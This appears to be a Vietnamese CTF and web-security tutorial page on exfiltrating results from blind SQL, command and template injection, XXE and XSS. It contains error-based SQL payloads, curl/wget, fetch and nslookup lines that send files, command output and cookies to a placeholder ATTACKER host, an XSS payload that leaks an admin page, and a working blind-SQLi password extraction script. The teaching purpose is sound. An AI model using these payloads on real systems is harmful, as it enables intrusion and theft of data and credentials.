# Đưa dữ liệu ra ngoài

Bạn đã tiêm được payload, server đã chạy nó, nhưng trang trả về không có gì khác thường. Đây là lúc nhiều người bỏ cuộc vì tưởng payload hỏng. Thực ra payload có thể đã chạy đúng, chỉ là **kết quả không được in ra**. Việc của bạn là tìm một kênh khác để lấy kết quả về.

Trang này liệt kê các kênh theo thứ tự từ dễ đến khó. Kênh nào cũng dùng được cho nhiều nhóm lỗi: SQL injection, command injection, template injection, XXE, XSS...

![Chọn kênh lấy dữ liệu](hinh-anh/kenh-lay-du-lieu.svg)

## Mục lục

- [Kênh 1: Ngay trong phản hồi](#kênh-1-ngay-trong-phản-hồi)
- [Kênh 2: Qua thông báo lỗi](#kênh-2-qua-thông-báo-lỗi)
- [Kênh 3: Qua khác biệt đúng/sai](#kênh-3-qua-khác-biệt-đúngsai)
- [Kênh 4: Qua thời gian phản hồi](#kênh-4-qua-thời-gian-phản-hồi)
- [Kênh 5: Qua kết nối ra ngoài (OOB)](#kênh-5-qua-kết-nối-ra-ngoài-oob)
- [Kênh 6: Khi máy đích không ra được Internet](#kênh-6-khi-máy-đích-không-ra-được-internet)
- [Script dò dữ liệu bằng tìm kiếm nhị phân](#script-dò-dữ-liệu-bằng-tìm-kiếm-nhị-phân)
- [Script nhận request đơn giản](#script-nhận-request-đơn-giản)
- [Mẹo xử lý dữ liệu khi đưa ra ngoài](#mẹo-xử-lý-dữ-liệu-khi-đưa-ra-ngoài)

## Kênh 1: Ngay trong phản hồi

Đây là trường hợp sướng nhất: kết quả nằm luôn trong trang trả về. Ví dụ UNION trong SQL injection, `{{7*7}}` hiện `49`, lệnh `id` in ra `uid=...`.

Có một bẫy nhỏ: kết quả **có** trong phản hồi nhưng bạn không thấy trên trình duyệt. Có thể nó nằm trong comment HTML, trong thẻ bị ẩn, trong header, hoặc bị cắt bớt. Luôn xem **phản hồi thô** trong Burp, đừng chỉ nhìn giao diện.

## Kênh 2: Qua thông báo lỗi

Nếu ứng dụng in lỗi chi tiết, bạn có thể **cố tình gây lỗi** sao cho thông báo lỗi chứa dữ liệu cần lấy:

| Nơi thực thi | Payload gây lỗi | Lỗi trả về chứa |
|---|---|---|
| MySQL | `AND extractvalue(1,concat(0x7e,(SELECT user())))` | `XPATH syntax error: '~root@localhost'` |
| PostgreSQL | `AND 1=CAST((SELECT version()) AS int)` | `invalid input syntax for type integer: "PostgreSQL 16..."` |
| MSSQL | `AND 1=CONVERT(int,(SELECT @@version))` | `Conversion failed when converting the nvarchar value '...'` |
| Python (eval, template) | `int(open('/flag').read())` | `invalid literal for int() with base 10: 'FLAG{...}'` |
| PHP | `include('/flag')` | Nội dung tệp không phải mã PHP được in thẳng ra |
| Java | `Integer.parseInt(...)` với dữ liệu cần lấy | `NumberFormatException: For input string: "..."` |

Chi tiết từng hệ có trong trang [SQL Injection](../SQL-Injection/README.md) và [Server-Side Template Injection](../Server-Side-Template-Injection/README.md).

## Kênh 3: Qua khác biệt đúng/sai

Ứng dụng không in dữ liệu, nhưng phản hồi **khác nhau** tuỳ điều kiện đúng hay sai: có hoặc không có kết quả tìm kiếm, "Chào mừng trở lại" hay không, mã 200 hay 500, độ dài khác nhau.

Khi đó bạn hỏi server từng câu hỏi có/không:

```text
Ký tự thứ 1 của mật khẩu có mã ASCII lớn hơn 77 không?   -> có
Lớn hơn 103 không?                                      -> không
Lớn hơn 90 không?                                       -> có
...
```

Với **tìm kiếm nhị phân**, mỗi ký tự chỉ tốn khoảng 7 request, thay vì gần 100 request nếu thử lần lượt từng ký tự. Vừa nhanh hơn, vừa nhẹ cho server. Xem [script mẫu](#script-dò-dữ-liệu-bằng-tìm-kiếm-nhị-phân) bên dưới.

## Kênh 4: Qua thời gian phản hồi

Khi phản hồi giống hệt nhau trong mọi trường hợp, bạn vẫn có thể bắt server **chờ** một khoảng khi điều kiện đúng:

```text
MySQL:       AND IF(điều_kiện, SLEEP(2), 0)
PostgreSQL:  AND (SELECT CASE WHEN điều_kiện THEN pg_sleep(2) ELSE pg_sleep(0) END) IS NOT NULL
Shell:       if [ "$(cut -c1 /flag)" = "F" ]; then sleep 2; fi
```

Vài lưu ý để kết quả đáng tin và không làm phiền server:

- Đo thời gian phản hồi bình thường trước (thường dưới 0,5 giây) để chọn ngưỡng.
- Dùng độ trễ **nhỏ**, khoảng 1 đến 2 giây là đủ. Độ trễ lớn chỉ làm bạn chờ lâu hơn và giữ kết nối của server lâu hơn.
- Mạng có độ trễ dao động, nên lặp lại request khi kết quả sát ngưỡng.
- Kết hợp với tìm kiếm nhị phân để giảm số request.
- Tránh những cách "làm chậm" bằng tính toán nặng (băm lặp hàng triệu lần, vòng lặp bận). Chúng làm chậm cả server, ảnh hưởng tới người chơi khác.

## Kênh 5: Qua kết nối ra ngoài (OOB)

Nếu server ra được Internet, bạn bắt nó gửi dữ liệu tới máy mình qua HTTP hoặc DNS.

**Nơi nhận request:**

- **Burp Collaborator** (bản Pro): sinh sẵn tên miền, ghi lại cả truy vấn DNS lẫn request HTTP.
- **interactsh**: công cụ mã nguồn mở, có máy chủ công khai miễn phí, nhận được cả DNS.
- **webhook.site**, **RequestBin**: chỉ cần mở trang là có địa chỉ nhận HTTP.
- **Máy chủ riêng có IP công khai**: chạy [script nhận request](#script-nhận-request-đơn-giản) bên dưới.

**Gửi qua HTTP:**

```bash
curl https://ATTACKER/?d=$(cat /flag | base64 -w0)
wget -q -O- "https://ATTACKER/?d=$(id | base64 -w0)"
```

```javascript
fetch('https://ATTACKER/?d=' + encodeURIComponent(document.cookie))
```

**Gửi qua DNS** (dùng khi chỉ có DNS ra ngoài được, hoặc không có `curl`):

```bash
nslookup $(whoami).ATTACKER
# Mỗi nhãn DNS tối đa 63 ký tự và chỉ nên chứa chữ, số, dấu gạch: mã hoá hex rồi cắt nhỏ
for c in $(xxd -p -c 30 /flag); do nslookup $c.ATTACKER; done
```

## Kênh 6: Khi máy đích không ra được Internet

Rất nhiều bài CTF chặn kết nối ra ngoài, nhất là bài có bot. Đừng hoảng, vẫn còn nhiều đường:

- **Ghi kết quả vào chỗ đọc được qua web**: thư mục tĩnh (`/var/www/html/`, `static/`, `public/`), thư mục tải lên. Ví dụ command injection: `cat /flag > /var/www/html/static/kq.txt`, sau đó mở `/static/kq.txt`.
- **Ghi vào dữ liệu mà ứng dụng hiển thị cho bạn**: dùng chính tính năng của ứng dụng làm kênh. Ví dụ SQL injection ghi flag vào phần giới thiệu trong hồ sơ của bạn. Hoặc XSS trên trình duyệt của bot đọc trang bí mật rồi gửi nội dung thành một bình luận, một tin nhắn, một phản hồi mà bạn đọc được.
- **Đưa vào thông báo lỗi** (kênh 2) hoặc **khác biệt đúng/sai, thời gian** (kênh 3, 4). Các kênh này đều không cần kết nối ra ngoài.
- **Đọc qua tính năng khác của chính ứng dụng**: nếu ứng dụng có tính năng xem tệp, xem log, xuất báo cáo, hãy ghi kết quả vào chỗ tính năng đó đọc.

Ví dụ XSS trên trình duyệt của bot, bot không ra được Internet. Payload đọc trang chỉ admin xem được rồi đăng nội dung thành bình luận (bot đang đăng nhập nên request tự kèm cookie của bot):

```javascript
fetch('/admin/bi-mat')
  .then(r => r.text())
  .then(t => fetch('/api/binh-luan', {
    method: 'POST',
    headers: {'Content-Type': 'application/json'},
    body: JSON.stringify({noi_dung: t.slice(0, 2000)})
  }))
```

Đường dẫn `/admin/bi-mat` và `/api/binh-luan` chỉ là ví dụ, bạn thay bằng endpoint thật của bài. Nhớ dùng đúng định dạng body mà endpoint đó nhận (JSON, form) và lấy CSRF token nếu ứng dụng yêu cầu.

## Script dò dữ liệu bằng tìm kiếm nhị phân

Script dưới đây dùng được cho mọi kiểu lỗi **đúng/sai**. Bạn chỉ cần viết lại hàm `dung()` cho đúng bài. Ví dụ đang dùng SQL injection kiểu boolean trên MySQL hoặc PostgreSQL.

```python
import time
import requests

URL = "http://target/search"
s = requests.Session()
# s.proxies = {"http": "http://127.0.0.1:8080"}   # bật dòng này để xem request trong Burp

def dung(dieu_kien):
    """Gửi một request, trả về True nếu điều kiện đúng."""
    payload = f"abc' AND ({dieu_kien})-- -"
    r = s.get(URL, params={"q": payload}, timeout=10)
    time.sleep(0.2)                        # giữ nhịp vừa phải, không dồn dập
    return "Tìm thấy" in r.text            # dấu hiệu của trường hợp "đúng"

def lay_chuoi(bieu_thuc, do_dai_toi_da=100):
    ket_qua = ""
    for i in range(1, do_dai_toi_da + 1):
        thap, cao = 0, 127
        while thap < cao:                  # khoảng 7 request cho mỗi ký tự
            giua = (thap + cao) // 2
            if dung(f"ASCII(SUBSTRING(({bieu_thuc}),{i},1))>{giua}"):
                thap = giua + 1
            else:
                cao = giua
        if thap == 0:                      # hết chuỗi: SUBSTRING trả về chuỗi rỗng
            break
        ket_qua += chr(thap)
        print(ket_qua)
    return ket_qua

lay_chuoi("SELECT password FROM users WHERE username='admin'")
```

Ghi chú:

- Đổi tên hàm theo hệ quản trị: SQLite dùng `unicode(substr(...))`, Oracle dùng `ASCII(SUBSTR(...))`. Xem trang của từng hệ trong [SQL Injection](../SQL-Injection/README.md).
- Với kiểu **thời gian**, viết `dung()` theo kiểu đo thời gian: gửi payload có `SLEEP` có điều kiện, trả về `True` nếu phản hồi chậm hơn ngưỡng.
- Script dò từng ký tự ASCII (mã 1 đến 127), đủ cho flag thông thường.

## Script nhận request đơn giản

Chạy trên một máy có IP công khai (`python3 nhan.py 8000`). Script in ra đường dẫn, `User-Agent` và body của mọi request gửi tới, và cho phép `fetch` từ trang khác (CORS) để payload XSS gửi được dữ liệu.

```python
# nhan.py
import sys
from http.server import BaseHTTPRequestHandler, HTTPServer

class Nhan(BaseHTTPRequestHandler):
    def _ghi(self):
        do_dai = int(self.headers.get("Content-Length") or 0)
        body = self.rfile.read(do_dai).decode(errors="replace") if do_dai else ""
        print(f"\n[{self.client_address[0]}] {self.command} {self.path}", flush=True)
        print("User-Agent:", self.headers.get("User-Agent"), flush=True)
        if body:
            print("Body:", body, flush=True)
        self.send_response(200)
        self.send_header("Access-Control-Allow-Origin", "*")
        self.end_headers()
        self.wfile.write(b"ok")

    do_GET = do_POST = _ghi

    def do_OPTIONS(self):
        self.send_response(204)
        self.send_header("Access-Control-Allow-Origin", "*")
        self.send_header("Access-Control-Allow-Headers", "*")
        self.send_header("Access-Control-Allow-Methods", "GET, POST")
        self.end_headers()

    def log_message(self, *args):
        pass                               # tắt log mặc định cho gọn

cong = int(sys.argv[1]) if len(sys.argv) > 1 else 8000
HTTPServer(("0.0.0.0", cong), Nhan).serve_forever()
```

Nếu không có máy chủ riêng, bạn có thể chạy script trên máy mình rồi mở một đường hầm (ví dụ `cloudflared tunnel --url http://localhost:8000`) để có địa chỉ công khai tạm thời.

## Mẹo xử lý dữ liệu khi đưa ra ngoài

- **Mã hoá base64 hoặc hex trước khi gửi**: dữ liệu có xuống dòng, dấu cách, ký tự đặc biệt rất dễ làm hỏng URL hay câu lệnh. `base64 -w0` cho ra một dòng duy nhất.
- **Cắt nhỏ dữ liệu dài**: `head -c 100`, `cut -c1-50`, `SUBSTRING(x,1,30)`. Hàm `extractvalue` của MySQL chỉ in tối đa 32 ký tự trong lỗi, bạn phải lấy từng đoạn.
- **Mã hoá URL** khi đặt dữ liệu vào tham số: dùng `encodeURIComponent` trong JavaScript.
- **Gộp nhiều dòng thành một**: `GROUP_CONCAT` (MySQL, SQLite), `string_agg` (PostgreSQL), `ls | tr '\n' ','` trong shell.
